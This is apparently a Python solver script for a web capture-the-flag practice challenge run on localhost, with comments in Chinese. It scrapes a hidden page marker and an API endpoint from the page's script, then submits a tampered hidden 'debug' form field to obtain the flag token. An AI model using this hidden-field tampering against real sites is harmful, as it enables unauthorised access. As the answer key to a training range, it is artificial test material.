"""p03 预期解法：源码找标记 → 注释里的接口 → 改隐藏字段提交。"""
from __future__ import annotations

import json
import re
import urllib.error
import urllib.parse
import urllib.request


def _req(method, url, data=None, headers=None):
    body = data.encode() if isinstance(data, str) else data
    h = {"User-Agent": "range-selftest/1.0"}
    h.update(headers or {})
    req = urllib.request.Request(url, data=body, method=method, headers=h)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        with opener.open(req, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def solve(level, ctx, svcs):
    port = next(s["port"] for s in svcs if s["name"] == "site")
    base = f"http://127.0.0.1:{port}"

    status, page = _req("GET", base + "/")
    m = re.search(r'data-code="([^"]+)"', page)
    if not m:
        raise RuntimeError("首页源码里没有 data-code")
    code = m.group(1)

    status, js = _req("GET", base + "/static/app.js")
    m2 = re.search(r"(/api/notes)", js)
    mh = re.search(r"X-Page-Id", js)
    if not (m2 and mh):
        raise RuntimeError("脚本注释里没有接口或请求头信息")

    status, notes = _req("GET", base + m2.group(1), headers={"X-Page-Id": code})
    if status != 200:
        raise RuntimeError(f"带标记请求失败 {status}：{notes}")
    form_token = json.loads(notes).get("form_token", "")

    status, handbook = _req("GET", base + "/handbook")
    m3 = re.search(r'name="debug"\s+value="(\d)"', handbook)
    if not m3:
        raise RuntimeError("手册页里没有隐藏字段")
    body = urllib.parse.urlencode({"note": "部署", "debug": "1", "token": form_token})
    status, res = _req("POST", base + "/api/lookup", data=body,
                       headers={"Content-Type": "application/x-www-form-urlencoded"})
    if status != 200:
        raise RuntimeError(f"表单提交失败 {status}：{res}")
    data = json.loads(res)
    return data.get("token", "")
